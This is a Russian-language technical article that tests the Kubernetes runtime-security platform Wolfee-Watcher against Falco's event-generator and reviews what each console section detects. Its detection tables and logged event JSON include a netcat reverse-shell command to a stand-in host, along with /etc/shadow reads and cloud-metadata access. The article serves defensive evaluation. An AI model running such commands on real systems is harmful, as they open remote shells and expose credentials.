# Прогнали Falco event-generator через Wolfee-Watcher: что ловит open-source runtime-security для Kubernetes

Чистый кластер, Wolfee-Watcher 1.0.0 и полторы минуты работы `falcosecurity/event-generator`. Итог по подам генератора: сработали 7 runtime-политик, детектор аномалий выдал 63 события, аудит Kubernetes API дал 13 нарушений. Ниже по каждому разделу консоли разберём, как он устроен, что в нём видно после прогона и что прошло без алерта.

![Anomaly: события детектора аномалий после прогона event-generator](img/01-anomaly.png)

<cut />

## Что такое Wolfee-Watcher

Wolfee-Watcher — платформа runtime-безопасности для Kubernetes с открытым кодом (Apache 2.0). Центральный сервис `kvisior` отдаёт React-UI и API и держит движок правил. Вокруг него работают агенты на Go. Между всеми компонентами обязательный mTLS (TLS 1.3) без plaintext-фолбэка; сертификаты выпускает и ротирует `cert-server`. Ставится одним Helm-чартом.

| Слой | Компонент | Что даёт |
|---|---|---|
| Runtime | Tracee (eBPF) → `tracee-bridge` → Kafka | syscalls, tracepoints и LSM-хуки; правила и детектор аномалий работают на живом потоке |
| Kubernetes API | `sentry-audit` | validating admission webhook и чтение audit-лога kube-apiserver |
| Образы | `scanner-agent` | Trivy плюс EPSS, CISA KEV, публичные PoC и БДУ ФСТЭК |
| Состояние кластера | `sensor` | снимок workloads, RBAC, NetworkPolicy, метаданных секретов и вебхуков |
| Расследование | `forensic-watcher`, `honey-operator`, `audit-runner` | слой файловой системы и история событий по поду, приманки, kube-bench и kube-hunter |

Есть два варианта установки. В standalone UI и PostgreSQL живут в самом кластере. В варианте hub + edge один UI обслуживает много кластеров, а данные лежат в общей базе хаба или в отдельной базе на каждый кластер. Каждая строка в базе помечена `cluster_id`, который берётся из mTLS-сертификата агента. Переключатель кластера — в шапке любой страницы.

![Архитектура Wolfee-Watcher](img/00-architecture.png)

## Стенд и методика

- одна нода: Kubernetes 1.30.14, CentOS Stream 9, ядро 5.14, containerd 2.2, 4 vCPU, 8 ГБ RAM, Cilium 1.18;
- Wolfee-Watcher 1.0.0, Tracee 0.24.1, Kafka из трёх брокеров;
- перед прогоном удалили все тестовые нагрузки и очистили таблицы событий: всё, что видно на скриншотах, появилось после запуска генератора.

Генератор ставили из официального чарта, по одному прогону в каждом режиме:

```bash
helm repo add falcosecurity https://falcosecurity.github.io/charts

helm install eg-syscall falcosecurity/event-generator --version 0.4.0 \
  -n event-generator --create-namespace \
  --set config.actions="^syscall" --set config.loop=false

helm install eg-k8saudit falcosecurity/event-generator --version 0.4.0 \
  -n event-generator \
  --set config.actions="^k8saudit" --set config.loop=false
```

Режим `syscall` перебрал 66 действий, 7 из них пропустил. В образе нет `capsh`, `crontab` и `sudoedit`, два действия не применимы к контейнеру, а `pkexec` для проверки CVE-2021-4034 не запустился. Режим `k8saudit` выполнил 13 действий. Он создал Deployment'ы с privileged, hostNetwork и чувствительным монтированием, NodePort-сервис, ConfigMap с приватным ключом, роли с wildcard и правами на exec и запись, а через 10–30 секунд всё это удалил.

## Violations: срабатывания политик

Violations собирает срабатывания политик из Policy Management. Вкладки соответствуют типам политик:

| Вкладка | Что проверяется |
|---|---|
| Syscalls | системные вызовы из потока Tracee: имя вызова плюс фильтры по пути, процессу, namespace и поду |
| Tracepoints | tracepoint'ы ядра, например запуск процесса или загрузка модуля |
| LSM Hooks | решения LSM, например `security_inode_unlink` на системном бинарнике |
| Build | образы и реестры: образ не из доверенного реестра, `curl \| sh` в слое |
| Deploy | спецификации workload'ов: privileged, `hostPID`, нет лимитов |
| Audit | действия в Kubernetes API по audit-правилам |

У каждой строки две кнопки. **Silent** глушит всю категорию до ручного снятия, **FP** скрывает один экземпляр как ложное срабатывание на 7 дней.

![Violations, вкладка Audit: 13 нарушений от event-generator](img/02-violations-audit.png)

На стенде заведено 14 runtime-политик:

- syscall-правила на `setns`, `pivot_root`, `unshare`, `mount`, `chroot`, `ptrace`, `process_vm_writev`, `init_module`, `finit_module`, `memfd_create` и `socket(AF_PACKET)`;
- два правила на `openat` с фильтром пути: `/etc/shadow` и токен ServiceAccount;
- одно Binary-правило на `nc`.

На прогоне сработали:

| Действие event-generator | Политика | Severity | Ключевые поля события |
|---|---|---|---|
| `FilelessExecutionViaMemfdCreate` | Fileless execution: memfd_create | CRITICAL | `memfd_create(name="program")` |
| вызов `setns` процессом генератора | Container escape: setns | CRITICAL | `setns(fd=0, nstype=0)` |
| `ReadSensitiveFileUntrusted` от имени `httpd` | Sensitive file read: /etc/shadow | HIGH | `openat("/etc/shadow")`, процесс `httpd` |
| `PacketSocketCreatedInContainer` | Raw packet socket (AF_PACKET) | HIGH | `socket(domain=17, type=3)`, процесс `nmap` |
| `NetcatRemoteCodeExecutionInContainer` | Binary: nc | HIGH | `nc -e /bin/sh example.com 22` |
| `PtraceAntiDebugAttempt` | Process injection: ptrace | HIGH | `ptrace(request=17)` |
| чтение каталога ServiceAccount подом `k8saudit` | Service account token read | MEDIUM | `openat(.../serviceaccount/ca.crt)` |

Нарушение несёт всё, что нужно для разбора без захода на ноду: под, контейнер, образ, ID контейнера, PID, UID, полную командную строку и тип события. Так выглядит reverse shell через netcat:

```json
{
  "namespace": "event-generator",
  "pod": "eg-syscall-event-generator-zdcmt",
  "container": "event-generator",
  "image": "docker.io/falcosecurity/event-generator:latest",
  "process": "nc.openbsd",
  "execpath": "/usr/bin/nc.openbsd",
  "cmdline": "/usr/bin/nc -e /bin/sh example.com 22",
  "event_kind": "tracepoint",
  "syscall": "sched_process_exec",
  "uid": 0,
  "pid": 3939231,
  "podIP": "10.244.0.94"
}
```

Binary-правило сработало на tracepoint `sched_process_exec`, а не на `execve`. Поэтому в событие попадает реальный путь бинарника (`nc.openbsd`), а не только имя симлинка.

## Anomaly: детектор без правил

`anomaly-detector` читает тот же поток из Kafka. На этапе наблюдения он строит для каждого deployment базовую линию бинарников, сетевых соединений и процессов, затем фиксирует её (`baseline: locked`) и сообщает об отклонениях. Политики ему не нужны. Это страница со скриншота в начале статьи.

Сверху счётчики по группам, они же фильтры:

| Группа | Типы событий |
|---|---|
| Network Syscalls | `unauthorized_flow` (соединение вне базовой линии), `suspicious_port` (C2, майнинг, бэкдор-порты), `port_scan`, `policy_blocked`, `suspicious_bind`, `unexpected_listen` |
| Evil Syscalls | `unexpected_binary`, `binary_tampering`, `fileless_exec`, `process_injection`, `container_escape`, `raw_socket`, `kernel_module_load`, `ebpf_load`, `privilege_escalation`, `io_uring` |
| Images | `digest_change`: у работающего образа сменился digest при том же теге |
| Honeypot Hits | `honeypot_probe`: обращение к приманке |

После прогона на странице 66 событий: 52 в Evil Syscalls, 11 в Network Syscalls и 3 смены digest. 63 из них пришли с подов генератора. Справа — карточка события: источник (namespace, deployment, под, IP, контейнер, процесс, ServiceAccount), получатель и состояние базовой линии. Каждое событие можно подтвердить (ACK), пометить ложным (FP) или удалить. Кнопка Reference открывает описание всех типов, а Silent — список заглушенных.

| Действие event-generator | Тип аномалии | Что в событии |
|---|---|---|
| `ExecutionFromDevShm` | unexpected_binary | запуск `/dev/shm/falco-event-generator-...-ExecutionFromDevShm-....sh` |
| `DropAndExecuteNewBinaryInContainer` | unexpected_binary, binary_tampering | новый бинарник в `/usr/bin`, затем `security_inode_unlink` |
| `ModifyBinaryDirs` | binary_tampering | `security_inode_rename` над `/usr/bin/true` |
| `KubernetesClientToolLaunchedInContainer` | unexpected_binary | `kubectl` из `/tmp` |
| `LaunchIngressRemoteFileCopyToolsInContainer` | unexpected_binary | `wget`, `scp` |
| `ContactEC2InstanceMetadataServiceFromContainer` | unauthorized_flow | `nc` → `169.254.169.254:80` |
| `NetcatRemoteCodeExecutionInContainer` | suspicious_port | `nc` → `:22`, метка порта `ssh` |
| `FilelessExecutionViaMemfdCreate` | fileless_exec | `memfd_create` и следом `execve`, процесс `memfd:program` |
| `PacketSocketCreatedInContainer` | raw_socket | `socket(AF_PACKET, SOCK_RAW)` и `socket(AF_INET, SOCK_RAW)` |

Подмену бинарников детектор видит через LSM-хуки `security_inode_unlink`, `security_inode_rename` и `security_inode_symlink` на системных каталогах. Обращение к облачному metadata-сервису выглядит так:

```json
{
  "kind": "unauthorized_flow",
  "src_namespace": "event-generator",
  "src_pod": "eg-syscall-event-generator-zdcmt",
  "src_deployment": "eg-syscall-event",
  "src_service_account": "eg-syscall-event-generator",
  "src_process": "nc",
  "dst_ip": "169.254.169.254",
  "dst_port": 80,
  "protocol": "TCP",
  "syscall": "connect",
  "baseline_state": "locked"
}
```

## Audit logs: кто что сделал в Kubernetes API

У `sentry-audit` два источника, и в шапке страницы видно, что оба принимают события:

- **Admission webhook** видит create, update и delete объектов, exec, attach и port-forward, имя пользователя и группы. Работает на любом кластере, включая managed. Стоит с `failurePolicy: Ignore`, поэтому недоступный `sentry-audit` не блокирует API-сервер.
- **kube-apiserver log** добавляет IP источника, клиента, код ответа и чтения (`get`, `list`). Нужен включённый audit-лог на control plane.

Источники склеиваются не по времени, а точно. Webhook возвращает ID события в audit-аннотации, API-сервер пишет его в свою запись, а читатель лога отдаёт эту запись обратно. Отсюда строка «81% of changes matched to an API log record» над таблицей. С логом событие получает реальный аутентифицированный аккаунт даже при `kubectl --as`. IP источника берётся последним адресом в цепочке, поэтому подставить офисный адрес через `X-Forwarded-For` не выйдет.

![Audit logs: Monitoring и карточка события wildcard-resources-role](img/03-audit-logs.png)

Вкладки страницы:

| Вкладка | Что делает |
|---|---|
| Monitoring | живое окно последних 100, 200 или 500 событий, опасные подсвечены, режим «Dangerous only» |
| Investigation | поиск по сохранённым событиям: время, пользователь, namespace, действие, ресурс, IP, результат; гистограмма и группировка по пользователю или объекту |
| Rules | audit-правила: из коробки их 32 в группах Admission, Infrastructure, Pod Access, RBAC, Secrets, Spoofing и Workloads |
| Silent | заглушки шума с числом скрытых событий; правила и алерты по скрытым событиям продолжают работать |

У карточки события четыре вкладки: Summary, Object, API record и Raw. На скриншоте видно, что роль `wildcard-resources-role` создал не человек, а ServiceAccount генератора, с какого IP и каким клиентом (`event-generator/v0.13.0`). Источник: «Admission webhook, matched to an API log record».

Правило матчится по действию, ресурсу, namespace, имени объекта, пользователю или его типу, IP источника, результату и для exec — по подстроке команды. **Enabled** пишет нарушение, **Alert** дополнительно отправляет алерт каждый раз или после N совпадений за M минут.

На прогоне сработали:

| Что сделал генератор | Правило | Severity |
|---|---|---|
| создал ServiceAccount `vanilla-serviceaccount` | ServiceAccount created | MEDIUM |
| создал роли `pod-exec-role`, `write-privileges-role`, `wildcard-resources-role`, `vanilla-role` | Role created | MEDIUM |
| создал RoleBinding `vanilla-role-binding` | RoleBinding created | MEDIUM |
| `helm install` самого генератора: ServiceAccount, RoleBinding, ClusterRole | ServiceAccount created, RoleBinding created, ClusterRole created | MEDIUM, HIGH |

## Forensics: расследование по поду

Forensics открывается списком namespace, внутри — поды с числом событий за 24 часа. В списке остаются и удалённые поды: Deployment'ы, которые `k8saudit` создал и через секунды удалил, видны со статусом «terminated».

![Forensics: поды namespace event-generator, включая удалённые](img/04-forensics-pods.png)

Карточка пода состоит из пяти вкладок.

**Runtime Events.** Все события пода за окно 1, 6, 12 или 24 часа: счётчики по severity, число уникальных процессов, таймлайн с 5-минутными корзинами, фильтр по бинарникам. Здесь вместе лежат нарушения политик и аномалии, с пометкой источника (syscall, tracepoint, network). У пода генератора 110 событий и 35 уникальных процессов.

![Forensics: Runtime Events пода eg-syscall-event-generator](img/05-forensics-runtime.png)

**FS Diff.** Изменения файловой системы контейнера относительно образа. Кнопка **Watch** включает наблюдение. `forensic-watcher`, DaemonSet на каждой ноде, находит overlay-монтирование контейнера в `/proc/self/mounts`, берёт из него `upperdir` (снапшот containerd) и раз в 2 минуты сравнивает верхний слой с предыдущим снимком. Если файла нет в нижних слоях образа, он помечается ADDED; если есть — MODIFIED; whiteout означает DELETED, непрозрачный каталог — REPLACED. Пометка «before watch» означает, что изменение уже лежало в слое в момент включения наблюдения. История изменений остаётся после удаления пода.

![Forensics: FS Diff пода генератора](img/06-forensics-fsdiff.png)

На скриншоте `/etc/shadow` и `/usr/bin/true` отмечены MODIFIED с датой изменения из образа. Overlayfs скопировал их в верхний слой (copy-up), потому что генератор создавал на них ссылки и переименовывал. Runtime-политики на это не сработали бы, а FS Diff показывает.

**Syscall Watch, LSM Watch, Tracepoint Watch.** Точечная запись для одного пода. Выбираете системные вызовы, LSM-хуки или tracepoint'ы из списка с описаниями (`ptrace`, `memfd_create`, `setns`, `bpf`, `io_uring_setup`, `connect`, `sendto` и другие) и задаёте им severity. Запись включается только для этого пода и не трогает общие политики.

### Upper Dir: весь верхний слой контейнера одним архивом

Кнопка **Upper Dir** скачивает верхний слой overlayfs контейнера целиком в `fs-diff-<ns>-<pod>-<timestamp>.tar.gz`. В архив попадает всё, что контейнер создал или изменил с момента старта: подброшенные бинарники, скрипты в `/tmp` и `/dev/shm`, изменённые конфиги, переименованные системные файлы. Удалённые файлы в overlayfs хранятся как whiteout'ы, поэтому их список кладётся в архив отдельным файлом `WOLFEE-DELETED-FILES.txt`.

Как это устроено:

- слой читается прямо с ноды через `forensic-watcher`, без `kubectl exec` в под и без остановки контейнера; процессы контейнера в выгрузке не участвуют;
- наблюдение (Watch) для этого не нужно: каталог находится по ID контейнера, пока его overlay-монтирование есть на ноде;
- лимиты: до 10 000 записей и 512 МиБ на слой, файлы больше 128 МиБ пропускаются, кэши apt не выгружаются, одновременно идут не больше двух выгрузок.

Рядом кнопка **Logs** выгружает логи контейнера за 1, 3, 6, 12 или 24 часа, включая предыдущий запуск контейнера после рестарта.

## Honeypot: приманки внутри кластера

Приманка разворачивается из UI. Есть девять сервисов: PostgreSQL, MySQL, Redis и Elasticsearch (StatefulSet), DNS, SSH, HTTP, FTP и SMTP (Deployment). Задаёте имя и namespace, и `honey-operator` создаёт workload, Service и NetworkPolicy, которые выглядят как обычный Helm-релиз: стандартные метки `app.kubernetes.io`, никаких маркеров ловушки.

![Honeypot: создание приманки PostgreSQL](img/11-honeypot-create.png)

Обращения ловит детектор аномалий. Каждые 15 секунд он перечитывает список приманок (ClusterIP, порт, селектор) и сверяет с ним каждый `connect` из потока eBPF. Совпадение превращается в событие `honeypot_probe` с подом и ServiceAccount клиента — оно попадает в группу Honeypot Hits на странице Anomaly. Легитимному workload'у ходить в такую «базу» незачем, поэтому любое обращение — сигнал. Приманка отслеживается по UID workload'а, и при удалении `honey-operator` удаляет только свои объекты.

## Network Runtime

Три вкладки:

- **Graph** — граф NetworkPolicy: откуда, на какой порт и куда разрешён трафик, красный пунктир — запрет. На скриншоте видна только что созданная приманка: `postgres` в `default` принимает TCP:5432 откуда угодно, а весь её исходящий трафик запрещён (`deny all`), чтобы через неё нельзя было никуда пойти.
- **Events** — сетевые аномалии: соединения вне базовой линии, подозрительные порты, заблокированные политикой попытки.
- **Network Policies** — список политик с просмотром. Новую политику можно собрать в форме, получить YAML и скопировать его.

![Network Runtime: граф сетевых политик](img/07-network-runtime.png)

## RBAC: опасные права в ролях

Раздел разбирает все Role и ClusterRole кластера каждые 5 минут и ищет в них опасные комбинации прав. Правил 17:

| Severity | Что ищется |
|---|---|
| Critical | `approve` для CSR, `escalate` и `bind` на роли, `impersonate`, `pods/exec` и `pods/attach` |
| High | `nodes/proxy`, `serviceaccounts/token`, чтение секретов, создание RoleBinding, изменение и удаление подов, `pods/exec` |
| Medium | `nodes/status`, `services/status` (CVE-2020-8554), создание подов и ClusterRole |
| Low | wildcard-глагол `*` |

Сверху сводка: всего ролей, ClusterRole, Critical, High, роли с доступом к секретам и роли без привязок (Unbound). У каждой роли видны субъекты и найденные нарушения.

![RBAC: 133 роли, 10 Critical](img/08-rbac.png)

Здесь видна разница, которую не различает audit-правило «Role created»: ClusterRole `eg-k8saudit-event-generator` получила Critical за `rce privileged`, чтение секретов и создание RoleBinding.

## Vulnerability Mgmt: CVE, риск и БДУ ФСТЭК

`scanner-agent` сканирует Trivy каждый образ, запущенный в кластере, и дообогащает находки:

- **EPSS** с api.first.org — вероятность эксплуатации в ближайшие 30 дней;
- **CISA KEV** — уязвимость эксплуатируется в реальных атаках;
- **PoC** — публичные эксплойты из PoC-in-GitHub;
- **БДУ ФСТЭК** — идентификатор и уровень опасности по банку данных угроз.

Вкладки: CVEs, Images, Deployments, Nodes и Libs, то есть те же уязвимости в разрезе образа, workload'а, ноды и библиотеки. Сканирование запускается по расписанию (Schedule) или вручную (Scan All Images), выгрузка — в CSV и PDF. На стенде 73 CVE в 4 образах, 72 из них исправимы, 14 с публичным PoC, в KEV ни одной. Два образа отсканировать не удалось, и UI честно показывает это в шапке.

![Vulnerability Mgmt: CVE с колонкой БДУ](img/09-vulnmgmt.png)

**Risk** считается так: `(CVSS/10 × 0,6 + EPSS × 0,4) × 100`, а без EPSS — просто `CVSS × 10`. Для CVE-2022-37434 в zlib: (9,8/10 × 0,6 + 0,1897 × 0,4) × 100 = 66, как в таблице. Поэтому CVE с CVSS 7,5 и EPSS 20% стоит в списке выше, чем с CVSS 8,8 и EPSS 1,5%.

### Как CVE сопоставляется с БДУ

Колонка BDU появляется благодаря выгрузке банка данных угроз ФСТЭК (`vulxml`). `scanner-agent` берёт её из локального файла или скачивает архив `https://bdu.fstec.ru/files/documents/vulxml.zip` и обновляет раз в 24 часа. Из каждой записи БДУ он вынимает все CVE-идентификаторы (блок `identifiers` с типом CVE и списки CVE) и строит индекс «CVE → BDU». На стенде это 78 295 сопоставлений и 85 614 карточек БДУ. Каждая CVE из отчёта Trivy ищется в индексе, и находка получает:

- идентификатор вида `BDU:2022-05325`;
- уровень опасности по шкале ФСТЭК;
- карточку БДУ: CWE, уязвимое ПО и версии, платформы, источники и другие идентификаторы.

Если CVE встречается в нескольких записях БДУ, берётся первая. Если в БДУ записи нет, колонка пустая: на скриншоте так у CVE-2026-8643. Самого файла БДУ в репозитории нет, его нужно скачать с сайта ФСТЭК и подложить `scanner-agent`, либо дать агенту доступ к bdu.fstec.ru.

## Compliance

Пять стандартов: CIS Kubernetes 1.5, NIST 800-190, PCI DSS, HIPAA и Приказ ФСТЭК № 118. Проверки считаются по снимку кластера от `sensor`, результатам сканирования и аномалиям. Каждый контроль показывает, сколько объектов его проходят (например, «No privileged containers — 23/24 entities passing»), а категории RBAC, Pod Security, Network, Secrets и General дают процент по группе. Пересчёт идёт раз в 10 минут или по кнопке Scan now. kube-bench и kube-hunter запускаются отдельно, в разделе Audit, с сохранением каждого запуска и PDF-отчётом.

![Compliance: CIS, NIST, PCI DSS, HIPAA, ФСТЭК 118](img/10-compliance.png)

## Что не поймали и почему

Это самый полезный итог прогона: по нему видно, какие правила нужно дописать под свой кластер.

| Что прошло без нарушения | Почему | Чем закрыть |
|---|---|---|
| Deployment'ы с privileged, hostNetwork и hostPath на чувствительные пути | правила `Deployment created` и `Pod created` выключены по умолчанию, Deploy-политик на стенде нет, а генератор удалил поды через 10–30 секунд | Deploy-политики на privileged, hostPID и отсутствие лимитов; audit-правило на создание workload'ов с алертом |
| NodePort-сервис, ConfigMap с приватным ключом | встроенного audit-правила на создание Service и ConfigMap нет | собственное audit-правило в Audit logs → Rules |
| запись в `/etc` и `/root`, чтение `~/.ssh` и `.bashrc`, ключ в `authorized_keys`, очистка логов, удаление истории shell, чтение `/proc/*/environ` | генератор делает это обычными `open` и `write` из своего процесса: нового бинарника нет, системные каталоги не трогаются, политик на эти пути нет | runtime-политики на `openat` с фильтром пути; FS Diff и Upper Dir показывают изменённые файлы постфактум |
| разница между ролью с wildcard и обычной ролью | правило `Role created` не смотрит на содержимое роли, все четыре роли получили MEDIUM | раздел RBAC оценивает содержимое ролей |

Все эти действия при этом записаны: в Audit logs видны создание и удаление каждого объекта с пользователем, IP и клиентом, а удалённые поды остаются в Forensics.

## Что ещё есть в консоли

- **Risk** — workload'ы ранжируются по CVE, KEV и CIS-позиции; факторы риска: privileged, hostNetwork, hostPID, отсутствие лимитов, KEV и высокий EPSS.
- **Configuration Mgmt** — обозреватель ресурсов кластера: workloads, RBAC, ресурсы кластера, API-расширения, события нод, логи подов и YAML любого объекта.
- **Alert Log** — алерты из всех источников с доставкой в Discord, Mattermost и Jira. Алерт ставится в очередь в PostgreSQL и переотправляется с backoff, а агенты при недоступности центра пишут события на диск.
- **System Health** — состояние компонентов платформы.

## Как поставить

Standalone на один кластер:

```bash
deploy/build-images.sh

cd pkg/certgen && go run . -out ../../deploy/certs -namespace wolfee-watcher && cd ../..

kubectl create ns wolfee-watcher
kubectl apply -f deploy/certs/00-ca-key-secret.yaml -n wolfee-watcher

helm install wolfee-watcher ./helm -n wolfee-watcher \
  --set namespace.create=false \
  --set global.internalPushSecret="$(openssl rand -hex 32)" \
  --set ui.ingress.enabled=true \
  --set ui.ingress.host=kvisior.127.0.0.1.nip.io \
  --set ui.ingress.denyInternalPaths=true \
  --set networkPolicy.nodeCIDRs="{10.0.0.0/8}"

kubectl logs -n wolfee-watcher job/central-migrate
```

Последняя команда печатает одноразовый пароль `admin`. Что важно знать заранее:

- нужен containerd и ядро с eBPF (5.10 и новее); Tracee работает как привилегированный DaemonSet с `hostPID`;
- ставить только через Helm и без `--wait`: хук `central-migrate` и init-контейнеры `wait-for-schema` под `--wait` блокируют друг друга;
- тестовый CA в `deploy/certs/` хранится с ключом в репозитории, для продакшена нужен свой;
- для audit-лога включите `--audit-log-path` на kube-apiserver; на managed-кластерах (EKS, GKE, AKS) работает только webhook;
- Kafka и PostgreSQL нужно рассчитывать под поток событий: три брокера с `minIsr: 2` переживают рестарт одного из них.

## Итоги

- За полторы минуты event-generator перебрал 79 сценариев и выполнил 72. По каждому видно, сработало ли что-то и где.
- Политики и детектор аномалий вместе покрыли исполнение, сеть, подмену бинарников, fileless, ptrace и raw-сокеты. Детектор ловит новые бинарники и соединения без единого правила.
- Слабое место из коробки — файловые операции без нового бинарника и создание привилегированных workload'ов. Первое видно постфактум в FS Diff и Upper Dir, оба закрываются политиками в UI.
- Для расследования не нужно заходить на ноду. История событий пода, изменения файлов, логи и весь верхний слой контейнера доступны из консоли и остаются после удаления пода.
- Уязвимости сразу сопоставлены с БДУ ФСТЭК, а Compliance считает Приказ № 118 рядом с CIS и PCI DSS. Для российских компаний это экономит ручную работу.
